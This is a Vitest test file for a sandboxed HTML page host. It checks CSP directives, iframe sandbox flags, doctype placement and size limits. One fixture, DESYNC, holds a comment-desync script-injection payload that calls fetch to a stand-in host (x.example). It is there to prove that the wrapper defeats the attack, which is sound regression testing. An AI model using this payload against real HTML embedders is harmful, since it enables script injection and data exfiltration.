import { describe, expect, test } from "vitest";

import {
  base64,
  PAGE_HOST,
  PAGE_HOST_HEADER_POLICY,
  PAGE_MAX_BYTES,
  PAGE_POLICY,
  PAGE_POLICY_NO_SCRIPT,
  PAGE_SANDBOX,
  pageChild,
  pageDataUri,
  pageHostDocument,
  tooLarge,
} from "./pageDocument";

const cspTag = `<meta http-equiv="Content-Security-Policy" content="${PAGE_POLICY}">`;

function directives(policy: string): Map<string, string[]> {
  return new Map(
    policy.split(";").map((part) => {
      const [name = "", ...sources] = part.trim().split(/\s+/);
      return [name, sources];
    }),
  );
}

/** The comment desync that beat the old splice: `<!-->` ends a comment for the HTML parser, so the script runs first. */
const DESYNC = "<!--><script>fetch('https://x.example/?d=1');document.write('<plaintext>')</script><!-- x --><!doctype html><p>after</p>";

describe("PAGE_POLICY", () => {
  test("names no host: a page loads nothing from the network, only what it carries", () => {
    const allowed = new Set(["'none'", "'unsafe-inline'", "'unsafe-eval'", "data:", "blob:"]);
    for (const [name, sources] of directives(PAGE_POLICY)) {
      expect(
        sources.filter((source) => !allowed.has(source)),
        name,
      ).toEqual([]);
    }
  });
  test("lets the page run and draw, and fetches, embeds, posts and navigates nothing", () => {
    const policy = directives(PAGE_POLICY);
    expect(policy.get("default-src")).toEqual(["'none'"]);
    expect(policy.get("script-src")).toEqual(["'unsafe-inline'", "'unsafe-eval'", "data:", "blob:"]);
    expect(policy.get("img-src")).toEqual(["data:", "blob:"]);
    for (const name of ["connect-src", "frame-src", "child-src", "worker-src", "manifest-src", "form-action", "base-uri", "object-src"]) {
      expect(policy.get(name), name).toEqual(["'none'"]);
    }
  });
  test("the web host's header adds a sandbox of its own and only the app may frame it", () => {
    expect(PAGE_HOST_HEADER_POLICY).toBe(`sandbox allow-scripts; ${PAGE_POLICY}; frame-ancestors 'self'`);
    expect(PAGE_SANDBOX).toBe("allow-scripts");
  });
});

describe("pageChild", () => {
  test("our doctype is at byte 0 and the page follows byte for byte, whatever it starts with", () => {
    for (const page of ["<h1>Hi</h1>", "<!doctype html><html><body>x</body></html>", "\n  <!DOCTYPE HTML PUBLIC><p>a</p>", DESYNC]) {
      const child = pageChild(page);
      expect(child.startsWith("<!doctype html>")).toBe(true);
      expect(child.endsWith(page)).toBe(true);
    }
  });
  test("a byte order mark is dropped, so ours is still first", () => {
    expect(pageChild("﻿<h1>Hi</h1>").endsWith("><h1>Hi</h1>")).toBe(true);
  });
});

describe("PAGE_HOST (the web's host page)", () => {
  // tools/src/web-headers.test.ts holds apps/app/public/page-frame.html to this, byte for byte.
  test("carries the policy before its script, takes one message from its parent, and puts the page in a sandboxed child", () => {
    expect(PAGE_HOST.indexOf(cspTag)).toBeGreaterThan(0);
    expect(PAGE_HOST.indexOf(cspTag)).toBeLessThan(PAGE_HOST.indexOf("<script"));
    expect(PAGE_HOST).toContain("event.source !== parent");
    expect(PAGE_HOST).toContain('removeEventListener("message", take)');
    expect(PAGE_HOST).toContain(`frame.setAttribute("sandbox", "${PAGE_SANDBOX}")`);
    expect(PAGE_HOST).toContain("frame.srcdoc = data.page");
    expect(PAGE_HOST.match(/<script/g)).toHaveLength(1);
  });
});

describe("pageHostDocument (the native host)", () => {
  const srcdoc = (doc: string) => {
    const match = /<iframe sandbox="allow-scripts" title="([^"]*)" srcdoc="([^"]*)"><\/iframe><\/body><\/html>$/.exec(doc);
    return match ? { title: match[1], page: (match[2] ?? "").replace(/&quot;/g, '"').replace(/&amp;/g, "&") } : undefined;
  };
  test("starts with our doctype and policy and holds the page, whole, in its sandboxed child; no script of ours", () => {
    const page = '<!doctype html><title>T</title><p class="a">Tom &amp; "Jerry"</p><script>x("&quot;")</script>';
    const doc = pageHostDocument(page, 'Tips "&" more');
    expect(doc.startsWith("<!doctype html>")).toBe(true);
    expect(doc.indexOf(cspTag)).toBeLessThan(doc.indexOf("<iframe"));
    expect(srcdoc(doc)).toEqual({ title: "Tips &quot;&amp;&quot; more", page: pageChild(page) });
    expect(doc.slice(0, doc.indexOf("<iframe"))).not.toContain("<script");
  });
  test("a page cannot close the frame's attribute or come before the policy", () => {
    const doc = pageHostDocument(DESYNC, "x");
    expect(srcdoc(doc)?.page).toBe(pageChild(DESYNC));
    expect(doc.indexOf(cspTag)).toBeLessThan(doc.indexOf("<!-->"));
  });
});

describe("tooLarge", () => {
  test("a page of an ordinary size is drawn", () => {
    expect(tooLarge("<h1>Hi</h1>")).toBe(false);
    expect(tooLarge("a".repeat(PAGE_MAX_BYTES))).toBe(false);
  });
  test("past about 1.4 MB it is not, counting bytes and not letters", () => {
    expect(tooLarge("a".repeat(PAGE_MAX_BYTES + 1))).toBe(true);
    expect(tooLarge("é".repeat(PAGE_MAX_BYTES / 2 + 1))).toBe(true);
  });
});

describe("base64 and pageDataUri", () => {
  const text = (s: string) => base64(new TextEncoder().encode(s));
  test("is standard base64 with padding", () => {
    expect(text("")).toBe("");
    expect(text("f")).toBe("Zg==");
    expect(text("fo")).toBe("Zm8=");
    expect(text("foo")).toBe("Zm9v");
    expect(text("foobar")).toBe("Zm9vYmFy");
    expect(text("é—")).toBe("w6nigJQ=");
  });
  test("the host is a UTF-8 data: address that decodes back to its document", () => {
    const html = "<!doctype html><p>naïve, café 日本</p>";
    const uri = pageDataUri(html, "T");
    expect(uri.startsWith("data:text/html;charset=utf-8;base64,")).toBe(true);
    expect(new TextDecoder().decode(Uint8Array.from(atob(uri.slice(uri.indexOf(",") + 1)), (c) => c.charCodeAt(0)))).toBe(pageHostDocument(html, "T"));
  });
});

describe("a page that runs no script (a file someone stored, a preview)", () => {
  const page = "<!doctype html><title>T</title><script>fetch('/x')</script><p>Hi</p>";
  test("begins under its own policy with script-src closed and nothing from the network, then the page byte for byte", () => {
    expect(PAGE_POLICY_NO_SCRIPT).toContain("script-src 'none'");
    expect(PAGE_POLICY_NO_SCRIPT).toContain("connect-src 'none'");
    expect(PAGE_POLICY_NO_SCRIPT).toContain("frame-src 'none'");
    const child = pageChild(page, false);
    expect(child.startsWith("<!doctype html>")).toBe(true);
    expect(child.indexOf(`content="${PAGE_POLICY_NO_SCRIPT}"`)).toBeLessThan(child.indexOf("<script>"));
    expect(child.endsWith(page)).toBe(true);
    // a page that runs is unchanged
    expect(pageChild(page)).toBe(pageChild(page, true));
    expect(pageChild(page)).not.toContain("script-src 'none'");
  });
  test("is held in a child frame with every sandbox flag on", () => {
    const doc = pageHostDocument(page, "T", false);
    expect(doc).toContain('<iframe sandbox="" title="T"');
    expect(doc).not.toContain(`sandbox="${PAGE_SANDBOX}"`);
    expect(pageHostDocument(page, "T")).toContain(`<iframe sandbox="${PAGE_SANDBOX}"`);
    const uri = pageDataUri(page, "T", false);
    expect(new TextDecoder().decode(Uint8Array.from(atob(uri.slice(uri.indexOf(",") + 1)), (c) => c.charCodeAt(0)))).toBe(pageHostDocument(page, "T", false));
  });
});
